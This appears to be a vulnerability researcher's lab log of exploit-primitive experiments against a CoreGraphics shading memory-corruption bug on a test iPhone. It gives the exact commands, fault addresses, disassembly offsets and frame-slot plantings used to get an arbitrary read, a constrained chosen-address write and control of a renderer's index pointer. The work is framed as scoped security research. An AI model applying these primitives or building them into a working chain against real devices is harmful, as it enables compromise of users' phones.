# AiPhone (T8140, iOS 27.0.1 / 24A446) — CVE-2026-112611 Type-5 shading primitive experiments

Date: 2026-12-17
Device: AiPhone, iPhone17,5 (T8140), UDID `<DEVICE_UDID_16E>`, iOS 27.0.1 / 24A446
Target process: SPBY Helper (`com.sptm-lab.SPBYHelper2`), uid 501, via `iproxy 2224` + `lab/spby_remote.py`
Raw command log: `results/shading_aiPhone_primitive_experiments_2026-12-17.txt`

## Summary

The CoreGraphics Type-5 shading primitive is a **same-process** memory corruption primitive. On this
24A446 T8140 build it gives:

1. An arbitrary 8-byte read of memory mapped in the helper's own address space, recovered through
   the SIGSEGV/SIGBUS fault address (`far`) at `_cg_shading_type5_draw+0x147950`.
2. A mapped/unmapped oracle from the faulting PC (`+0x147920` = target record fetch failed;
   `+0x147950` = record fetched, second-level dereference of its value failed).
3. A constrained 32-bit write: arbitrary-address 4-byte zero (`str wzr,[x22,#0xc]`) plus adjacent
   loop-index dwords (`str w26,[x22+4*i]`, values 6/7/8 at the observed span). No chosen-value
   arbitrary 64-bit write was demonstrated.
4. A constructed count=2 post-loop path (`fm23`, 89 CGFunction outputs) that preserves the real
   saved context/index/triangle/mesh slots and plants the final triangle-index array at
   `out[7..10]` (the location `out[95]` points to). That draw survives and produces a nonblank
   200x200 bitmap (169 nonzero pixels); an all-zero-index control produces 0 nonzero pixels.

All reads/writes are confined to the helper process. The helper holds no task port or other
authority over `systemstatusd` or the kernel; the exception is caught in-process by
`spby_catch_fault`, so the SSH helper survives faulting draws. Most malicious configurations
still fault before completing; the `fm23` construction below is an observed in-process render of
planted mesh/index data, not a cross-process or kernel primitive.

## Observed experiments

Commands were run as:

```
~/pwnenv/bin/python lab/spby_remote.py --host 127.0.0.1 --timeout 40 run "shading ..."
```

### 1. Mapped 8-byte read — CoreGraphics prologue

```
shading fm16 0x1a3318174 101 1
```

Result:

```
draw FAULTED sig=11 far=0x6db923e9d503237f pc=0x1a3318950 ...
```

`fm16` uses `records = ADDR`; the first faulting fake-mesh copy reads record index 6 (observed
register state `x28=2`, `x26=6`), so it loads the qword at `ADDR+0x30 = 0x1a33181a4` and
dereferences it. `far` is that qword:

- remote: `0x6db923e9d503237f` at runtime VA `0x1a33181a4`
- local 24A446 CoreGraphics file: offset `0x1471a4` = `7f2303d5e923b96d...`
  (little-endian qword `0x6db923e9d503237f`) — bit-exact match.

### 2. Pointer chase — second 8-byte read verified against file

```
shading fm16 0x1a34f8f24 101 1
```

Result:

```
draw FAULTED sig=11 far=0xd10443ffd503237f pc=0x1a3318950 ...
```

Reads `*(0x1a34f8f54)`. That address came from the pointer qword read in experiment 5
(`0x20857dbb0 -> 0x1a34f8f54`). Unsild by slide `0x1f5a4000` it is `0x183f54f54`, file offset
`0x327f54`, whose bytes are `7f2303d5ff4304d1...` (little-endian qword `0xd10443ffd503237f`).
The recovered value matches the local binary exactly, confirming a chained arbitrary read.

### 3. Read from `__cstring`

```
shading fm16 0x1a3924a9d 101 1
```

Result:

```
draw FAULTED sig=11 far=0x2064696c61766e69 pc=0x1a3318950 ...
```

`0x2064696c61766e69` little-endian bytes = `69 6e 76 61 6c 69 64 20` = `"invalid "`, matching
the 24A446 CoreGraphics `__cstring` at `0x184380acd` (`"invalid shading ..."`).

### 4. Unmapped-target oracle

```
shading fm16 0x1000 101 1
```

Result:

```
draw FAULTED sig=11 far=0x1030 pc=0x1a3318920 ...
```

The fault moves to the first record fetch (`_cg_shading_type5_draw+0x147920`) with
`far = ADDR+0x30 = 0x1030`, instead of the second-level value dereference at `+0x147950`.
So `pc` distinguishes “target not mapped/readable” from “target read, value is in `far`”.

### 5. Read of a pointer-valued qword using the scale argument

A normal `fm16` read of a qword whose value is itself a mapped pointer can let the copy loop
succeed instead of trapping on the value. Passing scale `0x10000` forces the value out of the
user VA range after reading it, so `far >> 16` yields the qword exactly:

```
shading fm16 0x20857db80 101 10000
```

Result:

```
draw FAULTED sig=11 far=0x1a34f8f540000 pc=0x1a3318950 ...
```

`0x1a34f8f540000 >> 16 = 0x1a34f8f54`, matching the qword at `0x20857dbb0` read independently
with `peekmem 0x20857dbb0 1` (`00020857dbb0: 00000001a34f8f54`), and unsilding to the
CoreGraphics `__TEXT` address validated by experiment 2.

### 6. Write-side probe — constrained 32-bit stores

`shading fm21 probe N` allocates a heap buffer, fills every dword with a nonzero pattern
(`0xdead0000_00000000 | (0x1000+i)`), plants `out[95] = probeAddr - 0x2c`, and reads the buffer
back after the caught fault. The 24A446 loop at `_cg_shading_type5_draw+0x1478e0..0x1479b0`
computes `x22 = base + (span << 4)` and performs:

- `str w26, [x22, x24, lsl #2]` — 32-bit record/vertex counter stores (`x24` is the inner
  vertex counter 0..2, so the address is `x22 + 4*x24`)
- `str wzr, [x22, #0xc]` — 32-bit zero store

In the observed fault state the outer index is `x28=2` and the record/vertex counter is `x26=6`,
so `x22 = (probeAddr - 0x2c) + 0x20 = probeAddr - 0xc`, giving writes at
`probeAddr-0xc, -8, -4` (values 6, 7, 8 when the vertex loop completes) and a zero at `probeAddr`.

`shading fm21 probe 3` (faults at the first copy after the first vertex store):

```
p-2 @0x150744030: 0xdead000000001006 -> 0x0000000600001006   (high dword := 6)
p0  @0x150744040: 0xdead000000001008 -> 0xdead000000000000   (low dword := 0)
```

`shading fm21 probe 2` (survives through all three vertex stores of the span, then faults at the
next span's `str wzr`):

```
p-2 @0x150744030: 0xdead000000001006 -> 0x0000000600001006   (high dword := 6)
p-1 @0x150744038: 0xdead000000001007 -> 0x0000000800000007   (low := 7, high := 8)
p0  @0x150744040: 0xdead000000001008 -> 0xdead000000000000   (low dword := 0)
```

Consequences:

- A chosen-address 4-byte zero write is real: set `out[95] = A - 0x2c`, and the
  `str wzr,[x22,#0xc]` lands at `A`.
- The adjacent nonzero dwords are loop-derived counter values (6/7/8 at this point in the
  render), not attacker-chosen data. No general chosen-value 64-bit write, arbitrary span write,
  or surviving bitmap/exfil was demonstrated.
- The writes occur in the helper's own heap, not in another process.

## Limits and caveats

- `shading rd` currently reports `no draw frame captured`: its stage-1 fp prediction uses the
  older `0xbd0` leak-to-draw-frame delta, whereas the current `runFM2Write` path calibrates
  `0x970` (the captured `fpoff=0` lines confirm `0x970` is exact here). `fm16`, `fm21`, `fm11`,
  `fm22`, and `fm23` are verified commands on this build.
- The write-probe / arbitrary-pointer loops still fault in those configurations (SIGSEGV/SIGBUS
  caught by the helper's own signal handler). The helper process remains usable afterward, but
  those draws do not complete into a bitmap. The separate `fm23` count=2 construction does
  complete and render the controlled mesh bitmap described in section 8.
- A direct kernel-address probe (`0xffffff8000000000`) was not usable as a scope test because
  the PDF slot encoding cannot cleanly carry NaN/huge bit patterns (that run took the
  `draw returned — SURVIVED` path without exercising the intended pointer). Process scope is
  bounded by the helper's uid-501 own-address-space execution and absence of any task port over
  other processes, not by that probe.

### 7. Loop-index / record-index discriminator (follow-up)

Additional probes were run to check which span/record index performs the first faulting copy:

| command | planted records | fault state |
|---|---|---|
| `shading fm17 -688` | `records = fp-0x2b0`; `records[0..5]=0x1000` (unmapped), `records[6]=0xdeadbeef` | `pc=0x1a3318950 far=0xdeadbeef`, `x28=2 x26=6` |
| `shading fm20 3 0 0x1111 0x2222 0x3333 0x4444 0x5555 0x6666 0x7777 0x8888 0x9999` | `records[0..8]` distinct/unmapped | `pc=0x1a3318950 far=0x7777` (= `records[6]`), `x28=2 x26=6` |
| `shading fmx 3 0` | `records[0]=0`, `records[1..8]=0x1934241a4` | `pc=0x1a3318950 far=0x1934241a4` (= `records[6]`, not `records[0]`) |

The fault-time frame from `shading fm21 probe 3` was also pulled back with
`readfile shading_dump.txt 0 6000` + `readfile shading_dump.txt 6000 10000` (15172 bytes,
2048 qwords below `fp`). Decoded slot values at the fault:

```
out[36..44] = 0x1934241a4 (all nine records)
out[79] = 0x3 (mesh bound), out[80] = out[36] address (mesh records pointer)
out[95] = probeAddr-0x2c, out[96] = 0x1, out[97] = mesh pointer
```

So at the fault `records[0..5]` were still the unmapped planted value, yet the first faulting
copy is `records[6]` at `x28=2, x26=6`. In the probe buffer, only the `x28=2` writes are visible
(`probeAddr-0xc` high dword = 6; `probeAddr` low dword zeroed); no `x28=0/1` writes appear at the
`probeAddr-0x2c`/`probeAddr-0x1c` positions. The static loop is not skipping spans 0/1: those spans
run normally against the real mesh, and vertex5's function output overwrites the loop's control
slots.

#### Resolved phase ordering and frame-slot overlap

From the 24A446 disassembly of `_cg_shading_type5_draw` (local `0x183d741a4`, runtime
`0x1a33181a4`; `/tmp/cg_draw_dis.txt`, `/tmp/cg_draw_sym.txt`) and the `fm11` probes:

- `x23 = fp-0x5a0` is the 72-byte-stride vertex buffer; `x21 = x23 + 72*x26`.
- The 98-double `_CGFunctionEvaluate` output starts at `x21+0x20` and covers 784 bytes. With
  `out[k] = fp-0x418 + 8*k`, the per-vertex output windows are:

  | global vertex `x26` | output window |
  |---|---|
  | 0 | `out[-45..52]` |
  | 1 | `out[-36..61]` |
  | 2 | `out[-27..70]` |
  | 3 | `out[-18..79]` |
  | 4 | `out[-9..88]` |
  | 5 | `out[0..97]` |

- `out[70]=fp-0x1e8` begins the fake mesh (`out[70]` refcount, `out[74]` scale, `out[77]` base,
  `out[79]` bound, `out[80]` records pointer). `out[95]=fp-0x120`, `out[96]=fp-0x118`, and
  `out[97]=fp-0x110` are the span-store base, loop count, and mesh-pointer control slots.
- Before phase-2, the real `CGTriangleMesh` created at `0x183d74238` is stored at `[fp-0x110]`
  (that is, in `out[97]`). The setup at `0x183d748ac..0x183d748dc` stores the real mesh's
  `[mesh+0x48]` span count in `out[96]` (`x25`) and the first VLA span-descriptor base in
  `out[95]` (`x24`); loop entry at `0x183d748c8` initializes `x28=0`, `x26=0`, `x19=fp-0xa0`,
  `x25=1.0`.
- Per span `x28`:
  1. `x22 = x24 + 16*x28`, then `str wzr,[x22,#0xc]` clears the span's `+0xc` dword.
  2. The mesh pointer is reloaded from `out[97]`, `[mesh+0x48]` is read as the bound, and if
     `x28 < bound` the three records `records[3*x28+0..2]` (base `[mesh+0x50]`) are transformed
     through `[mesh+0x38]`/`[mesh+0x20]` into `x19[0..2]` at `fp-0xa0`.
  3. Inner loop `x24=0..2`: `str w26,[x22,x24,lsl#2]` writes the global vertex counter;
     `x21=x23+72*x26`; `ldr q0,[x9]` loads from the transformed component pointer; when a shading
     function is present, `_CGFunctionEvaluate([x20+0x58], &d0, x2=x21+0x20)` writes 98 doubles;
     `str x25=1.0` writes the extra component at `[x21+0x20+8*x27]`; then `x26++`.
- The vertex calls `x26=2..4` rewrite the fake-mesh fields `out[70..88]` with the same planted
  values, but none reaches `out[95..97]`. Vertex5 (`x26=5`, the third vertex of span1) writes
  `out[0..97]`, overwriting the three control slots with the planted values:
  `out[95]=paramsBase`, `out[96]=planted count`, `out[97]=slot(70)` (fake mesh pointer).
- Span1 then ends; `x28` is incremented to 2 and compared to `[out[96]]` at `0x183d749c8`; the
  backward branch at `0x183d749d4` is `b.ne` (equality termination, not `<`). Therefore a planted
  count of 1, 3, or 5 differs from 2 and enters span2; a count of 2 would exit after span1.
- Span2 reloads the mesh pointer from the now-fake `out[97]` (bound `out[79]`, records pointer
  `out[80]`), and reloads `x24` from the now-planted `out[95]`. In `fm21 probe`, that makes
  `x22 = (probeAddr-0x2c)+0x20 = probeAddr-0xc`, so `str wzr` hits `probeAddr`, `str w26=6` hits
  `probeAddr-0xc`, and then `records[6]` faults at `ldr q0,[x9]`. For `bound<=2` the span2 record
  transform is skipped (`x28 < bound` is false), so stale `x19` component pointers are used and the
  loop continues into later spans, explaining the later frame/control corruption and faults at
  span3 (`pc=0x1a33188e4 far=0x3c`, `x28=3 x26=9` for `fm21 probe 2`).

Live `fm11` discriminators (`shading fm11 BOUND COUNT SPAN FPOFF`):

| command | fault-time control slots | fault |
|---|---|---|
| `shading fm11 101 1 4000 970` | `FRAME s96=0x1`, `s95=fp-0x170`, `s97=fp-0x1e8` | `pc=0x1a3318950 far=0x9fac37018`, `x28=2 x26=6` |
| `shading fm11 101 3 4000 970` | `FRAME s96=0x3`, `s95=fp-0x170`, `s97=fp-0x1e8` | `pc=0x1a3318950 far=0x9f0cbf018`, `x28=2 x26=6` |
| `shading fm11 101 2 4000 970` | `FRAME s96=0x2`, `s95=fp-0x170`, `s97=fp-0x1e8` | loop exits (equality); `pc=0x1a35c5738` (= `_RenderTriangleMesh+0x344`, local `0x184021738`), `far=0x145b049238`, `x28=0x16fd11500 x26=0` in the callee |

The `fm11` fault values are the planted `records[6]` values: with fake records pointer
`out[80]=slot(60)`, `records[6]=out[66]=7*slot(36)`, which equals `0x9fac37018` (`7*0x16cf75928`)
for count=1 and `0x9f0cbf018` (`7*0x16b8ad928`) for count=3. Both counts therefore confirm that
`out[96]` was overwritten and that the equality test sent execution into span2.

`fm11` count=2 instead confirms the loop-exit path: after span1 `x28` becomes 2, matches
`out[96]=0x2`, and control falls through past `0x183d749d4` to `_RenderTriangleMesh`
(`0x1840213f4`, runtime entry `0x1a35c53f4` = local `0x1840213f4` + slide `0x1f5a4000`; fault
`pc=0x1a35c5738` = +0x344). The call at `0x183d74a0c` passes:

- `x0 = fp-0x5a0` (the 6-entry, 72-byte-stride vertex buffer, `x26=6`),
- `x1 = x26` = 6,
- `x2 = out[95]` (planted `paramsBase` = `out[85]` address, used as the triangle-index array),
- `x3 = out[96]` (= planted count 2),
- `x4 = out[93]` (= `1.0` bits at this point),
- `x5 = fp-0xd8`, `x6 = fp-0xd0`.

The callee fault shows the index-array misuse directly: at `0x184021704..0x184021738` it reads
three 32-bit indices from `x23=0x16fd11ab0` (`out[85]` address). The marker qword at `out[85]`
(`0x0000414243444546`) gives `index[0]=0x43444546` and `index[1]=0x00004142` (observed
`x9=0x4142`), and `index[2]=0` (low dword at `out[86]`). It then computes
`x11 = x24 + 72*index[0] = 0x16fd11680 + 0x12eb337bb0 = 0x145b049230` (observed `x11`) and
faults at `ldr d0,[x11,#8]` with `far=x11+8=0x145b049238` (observed). Thus count=2 is the first
live observation of the post-loop `_RenderTriangleMesh` call and shows that `out[95]` becomes an
attacker-controlled pointer to the 3-int triangle index array while the output vertex buffer and
`out[96]` supply the vertex count and triangle/control argument.

The repeated `fm11` runs in the raw log close that discriminant: count=5
(`shading fm11 101 5 4000 970`) and count=0 (`shading fm11 101 0 4000 970`) both fault in
span2 at `pc=0x1a3318950 far=0xa0e3d3018` with `x28=2 x26=6`, while `BOUND=0/1/2, COUNT=1`
(`shading fm11 0/1/2 1 4000 970`) skip the span2 record transform (because `x28=2` is not
`< BOUND`) and continue into span3 at `pc=0x1a33188e4 far=0x3c` with `x28=3 x26=9`. This
confirms that the span2 `str wzr`/counter stores use the planted `out[95]` base; with
`BOUND <= 2` the record transform is skipped and later spans dereference stale `x19` pointers,
whereas the count=2 equality exit (`shading fm11 101 2`) proceeds to `_RenderTriangleMesh`.

### 8. Post-loop `_RenderTriangleMesh` and surviving `fm23` bitmap

The bitmap results below came from a verified rebuild/reinstall of `VTDraw.app` (CDHash
`d3562a36309d0f7b089c5f6533910cc0fd7d717c`) with post-draw `ctx.makeImage()` pixel statistics
and PNG saving added to `runFM2Write`.

`fm22` (98 CGFunction outputs) reproduces the post-loop fault after the renderer returns:

```
$ shading fm22
leak=... fp=... mesh=... recs=... src=...
 FRAME fp=... s70=0xffffffff s74=0x1 s77=0 s79=0x101 s80=... s85=0x100000000 s91=0x3ff0000000000000 s92=0x3ff0000000000000 s93=0x1 s94=0x3ff0000000000000 s95=... s96=0x2 s97=... savedsp=0x3ff0000000000000 canary=... s36=0x414243444546
draw FAULTED sig=11 far=0x3ff0000000000010 pc=0x1927e3f84 lr=0x192910a24 ...
```

At the fault `x0=0x3ff0000000000000` and `far = that value + 0x10`: vertex5's default function
output `1.0` overwrote `out[89]` (the saved `CGContextRef`), so the post-renderer save-gstate
call faults instead of reaching the bitmap composite.

`fm23` reduces the CGFunction output count to 89 (`shading fm23 59 ...`; `59` is parsed as hex
`0x59 = 89`). Vertex5 then stops at `out[88]`, leaving `out[89]` (saved context), `out[95]`
(real index-array pointer `&out[7]`), `out[96]` (real triangle count 2), and `out[97]` (real
`CGTriangleMesh*`) intact, while `out[93]` is 2 (components per vertex). The first `fm23 59`
run still faults inside `_RenderTriangleMesh` (`pc=0x192bbd744 far=0x1366ad8458 ...`,
`x21=2 x22=2 x23=0x16b2d8610 x26=0 x27=1`) because vertex5's default output `1.0` clobbered
the loop-built index VLA at `out[7]`: the index words became `1.0` bit patterns.

Planting the final triangle entries at `out[7..10]` restores valid indices after vertex5's
write:

```
$ shading fm23 59 101 2 7=0000000100000000 8=2 9=0000000400000003 10=5
draw returned — SURVIVED
bitmap: 200x200 bpr=224 bpp=8 bytes=44800 nonzero=169 bbox=(13,175)-(25,187) min=0 max=255 sum=43095 fnv=f313036c8ae2bc24
bitmap png: .../Documents/shading_bitmap.png (521 bytes)
```

The planted entries are `[0,1,2,pad=0]` and `[3,4,5,pad=0]`. A repeat of the same command
produced the same stats and `fnv`. Pulling the PNG (`lab/spby_remote.py pull shading_bitmap.png`)
yielded 521 bytes, SHA-256 `e96b0f3a9122b6d776c0e02a48d76ecac2e76463374c836e2de0ed0140f089cf`;
local decode confirms a 200x200 8-bit grayscale PNG with 169 nonzero pixels, all value 255,
inclusive bounding box `(13,175)-(25,187)` (a solid 13x13 block).

The all-zero index control:

```
$ shading fm23 59 101 2 7=0 8=0 9=0 10=0
draw returned — SURVIVED
bitmap: 200x200 bpr=224 bpp=8 bytes=44800 nonzero=0 bbox=(200,200)-(-1,-1) min=0 max=0 sum=0 fnv=628b1d4bb73e4f25
bitmap png: .../Documents/shading_bitmap.png (480 bytes)
```

An out-of-bounds index variant (`9=0000000800000007 10=b`, plus `14=0 15=0 50=0`) also
survived with different pixels: `nonzero=78 bbox=(13,176)-(24,187) sum=19890
fnv=cd40da722649211d`, PNG 529 bytes.

Interpretation ([O] observed / [I] static-path inference): `runFM2Write` allocates a fresh
200x200 gray context and draws only the PDF page. The local 24A446 disassembly of the caller
after `_RenderTriangleMesh` shows that the save-gstate / CGImage-wrap / `CGContextDrawImage`
composite runs only when the renderer returns true. [O] valid indices yield 169 pixels, zero
indices yield 0 pixels, and OOB indices yield 78 pixels in the same fresh context. [I] this is
consistent with `_RenderTriangleMesh` returning true and `CGContextDrawImage` compositing the
mesh image for the surviving `fm23` configuration. It demonstrates controlled in-process
rendering from the planted index array; it does **not** demonstrate cross-process memory
exfiltration, kernel read/write, or an arbitrary chosen-value write.
